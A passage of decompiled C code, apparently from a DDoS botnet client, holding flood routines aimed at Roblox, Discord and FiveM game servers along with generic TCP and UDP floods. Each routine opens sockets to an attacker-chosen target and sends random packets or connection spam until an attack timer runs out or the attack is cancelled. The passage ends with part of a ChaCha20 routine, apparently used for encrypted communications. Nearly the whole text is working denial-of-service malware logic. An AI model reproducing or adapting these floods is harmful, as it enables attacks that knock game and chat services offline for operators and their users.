      }
    }
    close(iVar3);
  }
  free(param_1);
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail();
}

// Function: mix_flood_thread @ 001027a0

undefined8 mix_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  time_t tVar6;
  time_t tVar7;
  undefined1 *puVar8;
  undefined1 *puVar9;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_45c;
  undefined8 local_458;
  undefined8 uStack_450;
  sockaddr local_448;
  undefined1 local_438 [1024];
  undefined1 local_38 [8];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar2 = inet_aton((char *)(param_1 + 9),&local_45c);
  if (iVar2 == 0) {
    local_45c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  iVar2 = socket(2,2,0);
  local_448.sa_data[0] = '\0';
  local_448.sa_data[1] = '\0';
  local_448.sa_data[2] = '\0';
  local_448.sa_data[3] = '\0';
  local_448.sa_data[4] = '\0';
  local_448.sa_data[5] = '\0';
  local_448.sa_family = 2;
  local_448.sa_data[6] = '\0';
  local_448.sa_data[7] = '\0';
  local_448.sa_data[8] = '\0';
  local_448.sa_data[9] = '\0';
  local_448.sa_data[10] = '\0';
  local_448.sa_data[0xb] = '\0';
  local_448.sa_data[0xc] = '\0';
  local_448.sa_data[0xd] = '\0';
  local_448.sa_data._0_2_ = htons(__hostshort);
  local_448.sa_data[2] = (undefined1)local_45c.s_addr;
  local_448.sa_data[3] = local_45c.s_addr._1_1_;
  local_448.sa_data[4] = local_45c.s_addr._2_1_;
  local_448.sa_data[5] = local_45c.s_addr._3_1_;
  puVar8 = local_438;
  do {
    puVar9 = puVar8 + 1;
    uVar3 = xorshift32_state ^ xorshift32_state << 0xd;
    uVar3 = uVar3 >> 0x11 ^ uVar3;
    xorshift32_state = uVar3 << 5 ^ uVar3;
    *puVar8 = (char)xorshift32_state;
    puVar8 = puVar9;
  } while (puVar9 != local_38);
  tVar6 = time((time_t *)0x0);
  iVar1 = param_1[0x2a];
  do {
    tVar7 = time((time_t *)0x0);
    if (iVar1 + tVar6 <= tVar7) {
LAB_001028fb:
      if (-1 < iVar2) {
        close(iVar2);
      }
      free(param_1);
      if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
        return 0;
      }
      __stack_chk_fail();
    }
    iVar4 = *param_1;
    pthread_mutex_lock((pthread_mutex_t *)attack_lock);
    if ((attack_running == 0) || (iVar4 != current_attack_id)) {
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      goto LAB_001028fb;
    }
    pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
    if (-1 < iVar2) {
      sendto(iVar2,local_438,0x400,0,&local_448,0x10);
    }
    iVar4 = socket(2,1,0);
    if (-1 < iVar4) {
      local_458 = _DAT_001153a0;
      uStack_450 = _UNK_001153a8;
      setsockopt(iVar4,1,0x15,&local_458,0x10);
      iVar5 = connect(iVar4,&local_448,0x10);
      if (iVar5 == 0) {
        send(iVar4,"GET / HTTP/1.1\r\n\r\n",0x12,0x4000);
      }
      close(iVar4);
    }
  } while( true );
}

// Function: roblox_flood_thread @ 001029f0

undefined8 roblox_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  undefined8 *__buf;
  uint uVar6;
  uint16_t __hostshort;
  long lVar7;
  uint uVar8;
  long in_FS_OFFSET;
  in_addr local_5c;
  sockaddr local_58;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_5c);
  if (iVar3 == 0) {
    local_5c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_58.sa_data[0] = '\0';
    local_58.sa_data[1] = '\0';
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_family = 2;
    local_58.sa_data[6] = '\0';
    local_58.sa_data[7] = '\0';
    local_58.sa_data[8] = '\0';
    local_58.sa_data[9] = '\0';
    local_58.sa_data[10] = '\0';
    local_58.sa_data[0xb] = '\0';
    local_58.sa_data[0xc] = '\0';
    local_58.sa_data[0xd] = '\0';
    local_58.sa_data._0_2_ = htons(__hostshort);
    local_58.sa_data[2] = (undefined1)local_5c.s_addr;
    local_58.sa_data[3] = local_5c.s_addr._1_1_;
    local_58.sa_data[4] = local_5c.s_addr._2_1_;
    local_58.sa_data[5] = local_5c.s_addr._3_1_;
    tVar4 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar5 = time((time_t *)0x0);
      if (tVar4 + iVar1 <= tVar5) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      uVar6 = xorshift32_state << 0xd ^ xorshift32_state;
      uVar6 = uVar6 >> 0x11 ^ uVar6;
      uVar6 = uVar6 << 5 ^ uVar6;
      uVar8 = uVar6 % 0x28b + 0x96;
      xorshift32_state = uVar6;
      __buf = (undefined8 *)malloc();
      if (__buf != (undefined8 *)0x0) {
        lVar7 = 0xc;
        *__buf = DAT_00115390;
        *(undefined4 *)(__buf + 1) = DAT_00115398;
        do {
          uVar6 = uVar6 << 0xd ^ uVar6;
          uVar6 = uVar6 >> 0x11 ^ uVar6;
          uVar6 = uVar6 << 5 ^ uVar6;
          *(char *)((long)__buf + lVar7) = (char)uVar6;
          lVar7 = lVar7 + 1;
        } while ((int)lVar7 < (int)uVar8);
        xorshift32_state = uVar6;
        sendto(iVar3,__buf,(ulong)uVar8,0,&local_58,0x10);
        free();
      }
    }
    close(iVar3);
  }
  free(param_1);
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail();
}

// Function: priv_flood_thread @ 00102c20

undefined8 priv_flood_thread(int *param_1)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  time_t tVar5;
  time_t tVar6;
  ssize_t sVar7;
  undefined1 *puVar8;
  undefined1 *puVar9;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_650;
  undefined4 local_64c;
  undefined8 local_648;
  undefined8 uStack_640;
  sockaddr local_638;
  undefined1 local_628 [1500];
  undefined1 local_4c [12];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = inet_aton((char *)(param_1 + 9),&local_650);
  if (iVar1 == 0) {
    local_650.s_addr = inet_addr("127.0.0.1");
  }
  puVar8 = local_628;
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  do {
    puVar9 = puVar8 + 1;
    uVar2 = xorshift32_state ^ xorshift32_state << 0xd;
    uVar2 = uVar2 >> 0x11 ^ uVar2;
    xorshift32_state = uVar2 << 5 ^ uVar2;
    *puVar8 = (char)xorshift32_state;
    puVar8 = puVar9;
  } while (puVar9 != local_4c);
  tVar5 = time((time_t *)0x0);
  iVar1 = param_1[0x2a];
  do {
    tVar6 = time((time_t *)0x0);
    if (iVar1 + tVar5 <= tVar6) {
LAB_00102d49:
      free(param_1);
      if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
        __stack_chk_fail();
      }
      return 0;
    }
    iVar3 = *param_1;
    pthread_mutex_lock((pthread_mutex_t *)attack_lock);
    if ((attack_running == 0) || (iVar3 != current_attack_id)) {
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      goto LAB_00102d49;
    }
    pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
    iVar3 = socket(2,1,0);
    if (-1 < iVar3) {
      local_638.sa_data[0] = '\0';
      local_638.sa_data[1] = '\0';
      local_638.sa_data[2] = '\0';
      local_638.sa_data[3] = '\0';
      local_638.sa_data[4] = '\0';
      local_638.sa_data[5] = '\0';
      local_638.sa_family = 2;
      local_638.sa_data[6] = '\0';
      local_638.sa_data[7] = '\0';
      local_638.sa_data[8] = '\0';
      local_638.sa_data[9] = '\0';
      local_638.sa_data[10] = '\0';
      local_638.sa_data[0xb] = '\0';
      local_638.sa_data[0xc] = '\0';
      local_638.sa_data[0xd] = '\0';
      local_638.sa_data._0_2_ = htons(__hostshort);
      local_648 = _DAT_001153b0;
      uStack_640 = _UNK_001153b8;
      local_638.sa_data[2] = (undefined1)local_650.s_addr;
      local_638.sa_data[3] = local_650.s_addr._1_1_;
      local_638.sa_data[4] = local_650.s_addr._2_1_;
      local_638.sa_data[5] = local_650.s_addr._3_1_;
      setsockopt(iVar3,1,0x15,&local_648,0x10);
      iVar4 = connect(iVar3,&local_638,0x10);
      if (iVar4 == 0) {
        local_64c = 1;
        setsockopt(iVar3,6,1,&local_64c,4);
        do {
          iVar4 = *param_1;
          pthread_mutex_lock((pthread_mutex_t *)attack_lock);
          if ((attack_running == 0) || (iVar4 != current_attack_id)) {
            pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
            break;
          }
          pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
          sVar7 = send(iVar3,local_628,0x5dc,0x4000);
        } while (0 < sVar7);
      }
      close(iVar3);
    }
  } while( true );
}

// Function: tcpbypass_thread @ 00102eb0

undefined8 tcpbypass_thread(int *param_1)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  time_t tVar5;
  time_t tVar6;
  ssize_t sVar7;
  undefined1 *puVar8;
  undefined1 *puVar9;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_520;
  undefined4 local_51c;
  undefined8 local_518;
  undefined8 uStack_510;
  sockaddr local_508;
  undefined1 local_4f8 [1200];
  undefined1 local_48 [8];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = inet_aton((char *)(param_1 + 9),&local_520);
  if (iVar1 == 0) {
    local_520.s_addr = inet_addr("127.0.0.1");
  }
  puVar8 = local_4f8;
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  do {
    puVar9 = puVar8 + 1;
    uVar2 = xorshift32_state ^ xorshift32_state << 0xd;
    uVar2 = uVar2 >> 0x11 ^ uVar2;
    xorshift32_state = uVar2 << 5 ^ uVar2;
    *puVar8 = (char)xorshift32_state;
    puVar8 = puVar9;
  } while (puVar9 != local_48);
  tVar5 = time((time_t *)0x0);
  iVar1 = param_1[0x2a];
  do {
    tVar6 = time((time_t *)0x0);
    if (iVar1 + tVar5 <= tVar6) {
LAB_00102fc9:
      free(param_1);
      if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
        __stack_chk_fail();
      }
      return 0;
    }
    iVar3 = *param_1;
    pthread_mutex_lock((pthread_mutex_t *)attack_lock);
    if ((attack_running == 0) || (iVar3 != current_attack_id)) {
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      goto LAB_00102fc9;
    }
    pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
    iVar3 = socket(2,1,0);
    if (-1 < iVar3) {
      local_508.sa_data[0] = '\0';
      local_508.sa_data[1] = '\0';
      local_508.sa_data[2] = '\0';
      local_508.sa_data[3] = '\0';
      local_508.sa_data[4] = '\0';
      local_508.sa_data[5] = '\0';
      local_508.sa_family = 2;
      local_508.sa_data[6] = '\0';
      local_508.sa_data[7] = '\0';
      local_508.sa_data[8] = '\0';
      local_508.sa_data[9] = '\0';
      local_508.sa_data[10] = '\0';
      local_508.sa_data[0xb] = '\0';
      local_508.sa_data[0xc] = '\0';
      local_508.sa_data[0xd] = '\0';
      local_508.sa_data._0_2_ = htons(__hostshort);
      local_518 = _DAT_001153b0;
      uStack_510 = _UNK_001153b8;
      local_508.sa_data[2] = (undefined1)local_520.s_addr;
      local_508.sa_data[3] = local_520.s_addr._1_1_;
      local_508.sa_data[4] = local_520.s_addr._2_1_;
      local_508.sa_data[5] = local_520.s_addr._3_1_;
      setsockopt(iVar3,1,0x15,&local_518,0x10);
      iVar4 = connect(iVar3,&local_508,0x10);
      if (iVar4 == 0) {
        local_51c = 1;
        setsockopt(iVar3,6,1,&local_51c,4);
        do {
          iVar4 = *param_1;
          pthread_mutex_lock((pthread_mutex_t *)attack_lock);
          if ((attack_running == 0) || (iVar4 != current_attack_id)) {
            pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
            break;
          }
          pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
          sVar7 = send(iVar3,local_4f8,0x4b0,0x4000);
        } while (0 < sVar7);
      }
      close(iVar3);
    }
  } while( true );
}

// Function: discord_flood_thread @ 00103130

undefined8 discord_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  time_t tVar5;
  time_t tVar6;
  long *plVar7;
  long *plVar8;
  uint16_t __hostshort;
  uint uVar9;
  int iVar10;
  long in_FS_OFFSET;
  in_addr local_cc;
  sockaddr local_c8;
  undefined2 local_b8;
  uint local_b6;
  ushort local_b2;
  uint local_b0;
  long local_ac [13];
  long local_40 [2];
  
  local_40[0] = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_cc);
  if (iVar3 == 0) {
    local_cc.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (__hostshort == 0) {
    __hostshort = 50000;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_c8.sa_data[0] = '\0';
    local_c8.sa_data[1] = '\0';
    local_c8.sa_data[2] = '\0';
    local_c8.sa_data[3] = '\0';
    local_c8.sa_data[4] = '\0';
    local_c8.sa_data[5] = '\0';
    local_c8.sa_family = 2;
    local_c8.sa_data[6] = '\0';
    local_c8.sa_data[7] = '\0';
    local_c8.sa_data[8] = '\0';
    local_c8.sa_data[9] = '\0';
    local_c8.sa_data[10] = '\0';
    local_c8.sa_data[0xb] = '\0';
    local_c8.sa_data[0xc] = '\0';
    local_c8.sa_data[0xd] = '\0';
    local_c8.sa_data._0_2_ = htons(__hostshort);
    local_b8 = 0x180;
    local_c8.sa_data[2] = (undefined1)local_cc.s_addr;
    local_c8.sa_data[3] = local_cc.s_addr._1_1_;
    local_c8.sa_data[4] = local_cc.s_addr._2_1_;
    local_c8.sa_data[5] = local_cc.s_addr._3_1_;
    uVar4 = xorshift32_state << 0xd ^ xorshift32_state;
    uVar4 = uVar4 >> 0x11 ^ uVar4;
    xorshift32_state = uVar4 << 5 ^ uVar4;
    local_b0 = xorshift32_state >> 0x18 | (xorshift32_state & 0xff0000) >> 8 |
               (xorshift32_state & 0xff00) << 8 | xorshift32_state << 0x18;
    plVar7 = local_ac;
    do {
      plVar8 = (long *)((long)plVar7 + 1);
      uVar4 = xorshift32_state ^ xorshift32_state << 0xd;
      uVar4 = uVar4 >> 0x11 ^ uVar4;
      xorshift32_state = uVar4 << 5 ^ uVar4;
      *(char *)plVar7 = (char)xorshift32_state;
      plVar7 = plVar8;
    } while (local_40 != plVar8);
    iVar10 = 1000;
    uVar4 = 0;
    tVar5 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    uVar9 = 0;
    while( true ) {
      tVar6 = time((time_t *)0x0);
      if (iVar1 + tVar5 <= tVar6) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      iVar10 = iVar10 + -1;
      if (iVar10 == 0) {
        tVar6 = time((time_t *)0x0);
        if (iVar1 + tVar5 <= tVar6) break;
        iVar10 = 1000;
      }
      uVar4 = uVar4 + 0x3c0;
      uVar9 = uVar9 + 1;
      local_b6 = ((uVar4 >> 8 & 0xff00 | uVar4 >> 0x18) << 8 | uVar9 & 0xff) << 8 |
                 uVar9 >> 8 & 0xff;
      local_b2 = (ushort)uVar4 << 8 | (ushort)uVar4 >> 8;
      sendto(iVar3,&local_b8,0x78,0,&local_c8,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_40[0] == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail();
}

// Function: fivem_flood_thread @ 001033a0

undefined8 fivem_flood_thread(int *param_1)

{
  int iVar1;
  uint16_t __hostshort;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  size_t sVar6;
  ssize_t sVar7;
  int *piVar8;
  uint uVar9;
  long lVar10;
  int *piVar11;
  uint uVar12;
  int *piVar13;
  ulong uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  long in_FS_OFFSET;
  byte bVar18;
  in_addr local_3a0;
  undefined4 local_39c;
  undefined8 local_398;
  undefined8 uStack_390;
  sockaddr local_388;
  int local_378 [126];
  undefined8 uStack_180;
  int local_178 [8];
  undefined1 local_158 [16];
  undefined4 local_148;
  undefined8 local_144;
  undefined1 local_13c [252];
  long local_40;
  
  bVar18 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar2 = inet_aton((char *)(param_1 + 9),&local_3a0);
  if (iVar2 == 0) {
    local_3a0.s_addr = inet_addr("127.0.0.1");
  }
  piVar13 = local_378;
  __hostshort = 0x75a8;
  if (*(uint16_t *)(param_1 + 0x29) != 0) {
    __hostshort = *(uint16_t *)(param_1 + 0x29);
  }
  uVar15 = 0;
  tVar4 = time((time_t *)0x0);
  iVar2 = param_1[0x2a];
  piVar8 = piVar13;
  for (lVar10 = 0x40; lVar10 != 0; lVar10 = lVar10 + -1) {
    piVar8[0] = -1;
    piVar8[1] = -1;
    piVar8 = piVar8 + (ulong)bVar18 * -4 + 2;
  }
LAB_00103450:
  tVar5 = time((time_t *)0x0);
  if (tVar5 < tVar4 + iVar2) {
    iVar3 = *param_1;
    pthread_mutex_lock((pthread_mutex_t *)attack_lock);
    if ((attack_running != 0) && (iVar3 == current_attack_id)) {
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      uVar16 = uVar15 + 1;
      uVar17 = uVar15 & 0x7f;
      iVar3 = local_378[uVar17];
      uVar15 = uVar16;
      if (iVar3 < 0) goto LAB_00103640;
      goto LAB_0010350e;
    }
    pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
  }
  do {
    if (-1 < *piVar13) {
      close(*piVar13);
    }
    piVar13 = piVar13 + 1;
  } while (local_178 != piVar13);
  free(param_1);
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    __stack_chk_fail();
  }
  return 0;
LAB_00103640:
  iVar3 = socket(2,1,0);
  local_378[uVar17] = iVar3;
  if (-1 < iVar3) {
    local_39c = 1;
    setsockopt(iVar3,6,1,&local_39c,4);
    local_398 = _DAT_001153b0;
    uStack_390 = _UNK_001153b8;
    setsockopt(iVar3,1,0x15,&local_398,0x10);
    uVar16 = fcntl(iVar3,3,0);
    fcntl(iVar3,4,(ulong)(uVar16 | 0x800));
    local_388.sa_data[0] = '\0';
    local_388.sa_data[1] = '\0';
    local_388.sa_data[2] = '\0';
    local_388.sa_data[3] = '\0';
    local_388.sa_data[4] = '\0';
    local_388.sa_data[5] = '\0';
    local_388.sa_family = 2;
    local_388.sa_data[6] = '\0';
    local_388.sa_data[7] = '\0';
    local_388.sa_data[8] = '\0';
    local_388.sa_data[9] = '\0';
    local_388.sa_data[10] = '\0';
    local_388.sa_data[0xb] = '\0';
    local_388.sa_data[0xc] = '\0';
    local_388.sa_data[0xd] = '\0';
    local_388.sa_data._0_2_ = htons(__hostshort);
    local_388.sa_data[2] = (undefined1)local_3a0.s_addr;
    local_388.sa_data[3] = local_3a0.s_addr._1_1_;
    local_388.sa_data[4] = local_3a0.s_addr._2_1_;
    local_388.sa_data[5] = local_3a0.s_addr._3_1_;
    connect(iVar3,&local_388,0x10);
LAB_0010350e:
    piVar8 = local_178;
    do {
      piVar11 = (int *)((long)piVar8 + 1);
      uVar16 = xorshift32_state ^ xorshift32_state << 0xd;
      uVar16 = uVar16 >> 0x11 ^ uVar16;
      xorshift32_state = uVar16 << 5 ^ uVar16;
      *(char *)piVar8 = "0123456789abcdef"[uVar16 & 0xf];
      piVar8 = piVar11;
    } while (piVar11 != (int *)local_158);
    local_158[0] = 0;
    local_148 = DAT_00115470;
    local_144 = 0xa7463656e6e6f63;
    sVar6 = strlen((char *)local_178);
    uVar16 = (uint)sVar6;
    if (uVar16 < 8) {
      if ((sVar6 & 4) == 0) {
        if (uVar16 != 0) {
          local_13c[0] = (undefined1)local_178[0];
          if ((sVar6 & 2) != 0) {
            *(undefined2 *)(local_13c + ((sVar6 & 0xffffffff) - 2)) =
                 *(undefined2 *)((long)local_178 + ((sVar6 & 0xffffffff) - 2));
          }
        }
      }
      else {
        local_13c._0_4_ = local_178[0];
        *(undefined4 *)(local_13c + ((sVar6 & 0xffffffff) - 4)) =
             *(undefined4 *)((long)local_178 + ((sVar6 & 0xffffffff) - 4));
      }
    }
    else {
      local_13c._0_8_ = CONCAT44(local_178[1],local_178[0]);
      *(undefined8 *)(local_13c + ((sVar6 & 0xffffffff) - 8)) =
           *(undefined8 *)((long)&uStack_180 + (sVar6 & 0xffffffff));
      uVar12 = (int)(local_13c + -(long)(local_13c + 4)) + uVar16 & 0xfffffff8;
      if (7 < uVar12) {
        uVar9 = 0;
        do {
          uVar14 = (ulong)uVar9;
          uVar9 = uVar9 + 8;
          *(undefined8 *)(local_13c + 4 + uVar14) =
               *(undefined8 *)
                ((long)local_178 + (uVar14 - (long)(local_13c + -(long)(local_13c + 4))));
        } while (uVar9 < uVar12);
      }
    }
    *(undefined1 *)((long)&local_148 + (long)(int)(uVar16 + 0xc)) = 10;
    sVar7 = send(iVar3,&local_148,(long)(int)(uVar16 + 0xd),0x4040);
    if ((int)sVar7 < 0) {
      piVar8 = __errno_location();
      iVar1 = *piVar8;
      if (((iVar1 != 0x20 && iVar1 != 0x68) && iVar1 != 0x6b) && (iVar1 != 0xb)) goto LAB_00103450;
    }
    close(iVar3);
    local_378[uVar17] = -1;
  }
  goto LAB_00103450;
}

// Function: get_architecture @ 001037a0

void get_architecture(char *param_1,size_t param_2)

{
  int iVar1;
  long in_FS_OFFSET;
  utsname local_198;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = uname(&local_198);
  if (iVar1 == 0) {
    snprintf(param_1,param_2,"%s",local_198.machine);
  }
  else {
    snprintf(param_1,param_2,"linux/unknown");
  }
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  __stack_chk_fail();
}

// Function: resolve_host @ 00103830

undefined8 resolve_host(char *param_1,in_addr *param_2)

{
  int iVar1;
  in_addr_t iVar2;
  
  iVar1 = inet_aton(param_1,param_2);
  if (iVar1 == 0) {
    iVar2 = inet_addr("127.0.0.1");
    param_2->s_addr = iVar2;
  }
  return 1;
}

// Function: attack_is_cancelled @ 00103860

bool attack_is_cancelled(int param_1)

{
  bool bVar1;
  bool bVar2;
  
  pthread_mutex_lock((pthread_mutex_t *)attack_lock);
  bVar1 = attack_running == 0;
  bVar2 = current_attack_id != param_1;
  pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
  return bVar1 || bVar2;
}

// Function: attack_unref @ 001038b0

void attack_unref(void)

{
  return;
}

// Function: chacha20_encrypt_stream @ 001038c0

void chacha20_encrypt_stream
               (ulong *param_1,ulong param_2,undefined8 *param_3,undefined8 *param_4,uint param_5)

{
  undefined8 uVar1;
  char cVar2;
  ushort uVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  short sVar11;
  short sVar12;
  short sVar13;
  short sVar14;
  short sVar15;
  short sVar16;
  short sVar17;
  short sVar18;
  short sVar19;
  short sVar20;
  short sVar21;
  short sVar22;
  short sVar23;
  short sVar24;
  short sVar25;
  undefined1 auVar26 [16];
  undefined1 auVar27 [16];
  undefined1 auVar28 [15];
  undefined1 auVar29 [15];
  undefined1 auVar30 [15];
  undefined1 auVar31 [15];
  undefined1 auVar32 [15];
  undefined1 auVar33 [15];
  undefined1 auVar34 [15];
  undefined1 auVar35 [15];
  undefined1 auVar36 [15];
  undefined1 auVar37 [15];
  ulong uVar38;
  ulong uVar39;
  undefined1 auVar40 [14];
  undefined1 auVar41 [12];
  unkbyte10 Var42;
  undefined1 auVar43 [16];
  undefined1 auVar44 [16];
  undefined1 auVar45 [16];
  undefined1 auVar46 [16];
  undefined1 auVar47 [14];
  undefined1 auVar48 [12];
  unkbyte10 Var49;
  unkbyte9 Var50;
  unkbyte9 Var51;
  undefined6 uVar52;
  undefined4 uVar53;
  undefined6 uVar54;
  undefined4 uVar55;
  undefined8 uVar56;
  uint auVar57 [2];
  uint auVar58 [2];
  uint uVar59;
  uint *puVar60;
  uint *puVar61;
  ulong uVar62;
  uint uVar63;
  uint *puVar64;
  ulong uVar65;
  uint *puVar66;
  ulong *puVar67;
  ulong *puVar68;
  uint uVar69;
  uint uVar70;
  uint uVar71;
  uint uVar72;
  ulong *puVar73;
  uint uVar74;
  uint uVar75;
  uint uVar76;
  long in_FS_OFFSET;
  undefined2 uVar77;
  undefined1 auVar83 [16];
  undefined1 auVar87 [16];
  undefined1 auVar91 [16];
  undefined1 auVar95 [16];
  undefined2 uVar97;
  undefined1 auVar103 [16];
  undefined1 auVar104 [16];
  undefined1 auVar107 [16];
  undefined1 auVar109 [16];
  undefined1 auVar113 [16];
  undefined1 auVar117 [16];
  undefined1 auVar121 [16];
  undefined1 auVar122 [16];
  undefined1 auVar123 [16];
  undefined1 auVar128 [16];
  undefined1 auVar129 [16];
  undefined1 auVar132 [16];
  ushort uVar133;
  ushort uVar137;
  ushort uVar138;
  ushort uVar139;
  ushort uVar140;
  ushort uVar141;
  ushort uVar142;
  ushort uVar143;
  undefined1 auVar134 [16];
  ushort uVar144;
  ushort uVar145;
  ushort uVar146;
  ushort uVar147;
  ushort uVar148;
  ushort uVar149;
  ushort uVar150;
  ushort uVar151;
  undefined2 uVar152;
  uint local_178;
  ulong local_170;
  ulong *local_160;
  int local_158;
  uint local_154;
  uint local_148 [2];
  uint auStack_140 [2];
  undefined8 local_138;
  undefined8 uStack_130;
  undefined8 local_128;
  undefined8 uStack_120;
  uint local_118;
  undefined8 uStack_114;
  uint uStack_10c;
  uint local_108 [16];
  uint local_c8;
  uint uStack_c4;
  uint uStack_c0;
  uint uStack_bc;
  uint local_b8;
  uint uStack_b4;
  uint uStack_b0;
  uint uStack_ac;
  uint local_a8;
  uint uStack_a4;
  uint uStack_a0;
  uint uStack_9c;
  uint local_98;
  uint uStack_94;
  uint uStack_90;
  uint uStack_8c;
  undefined1 local_88 [16];
  undefined2 local_78;
  undefined2 uStack_76;
  undefined2 uStack_74;
  undefined2 uStack_72;
  undefined2 uStack_70;
  undefined2 uStack_6e;
  undefined2 uStack_6c;
  undefined2 uStack_6a;
  undefined1 local_68 [16];
  undefined2 local_58;
  undefined2 uStack_56;
  undefined2 uStack_54;
  undefined2 uStack_52;
  undefined2 uStack_50;
  undefined2 uStack_4e;
  undefined2 uStack_4c;
  undefined2 uStack_4a;
  long local_40;
  undefined4 uVar78;
  undefined6 uVar79;
  undefined1 auVar84 [16];
  undefined1 auVar88 [16];
  undefined1 auVar92 [16];
  undefined8 uVar80;
  undefined1 auVar85 [16];
  undefined1 auVar89 [16];
  undefined1 auVar93 [16];
  undefined1 auVar81 [12];
  undefined1 auVar86 [16];
  undefined1 auVar90 [16];
  undefined1 auVar94 [16];
  undefined1 auVar82 [14];
  undefined1 auVar96 [16];
  undefined4 uVar98;
  undefined6 uVar99;
  undefined8 uVar100;
  undefined1 auVar105 [16];
  undefined1 auVar101 [12];
  undefined1 auVar106 [16];
  undefined1 auVar102 [14];
  undefined1 auVar108 [16];
  undefined1 auVar124 [16];
  undefined1 auVar110 [16];
  undefined1 auVar114 [16];
  undefined1 auVar118 [16];
  undefined1 auVar125 [16];
  undefined1 auVar111 [16];
  undefined1 auVar115 [16];
  undefined1 auVar119 [16];
  undefined1 auVar126 [16];
  undefined1 auVar112 [16];
  undefined1 auVar116 [16];
  undefined1 auVar120 [16];
  undefined1 auVar127 [16];
  undefined1 auVar130 [16];
  undefined1 auVar131 [16];
  undefined1 auVar135 [16];
  undefined1 auVar136 [16];
  
  uVar56 = s_expand_3_tbyte_kPoseidonCustomCh_001153c0._8_8_;
  local_138 = *param_3;
  uStack_130 = param_3[1];
  local_128 = param_3[2];
  uStack_120 = param_3[3];
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar1 = *param_4;
  local_118 = param_5;
  local_148 = (uint  [2])s_expand_3_tbyte_kPoseidonCustomCh_001153c0._0_8_;
  auVar57 = local_148;
  auStack_140 = (uint  [2])s_expand_3_tbyte_kPoseidonCustomCh_001153c0._8_8_;
  auVar58 = auStack_140;
  uStack_114 = uVar1;
  uVar1 = uStack_114;
  uStack_10c = *(uint *)(param_4 + 1);
  if (param_2 != 0) {
    local_154 = param_5 + 1;
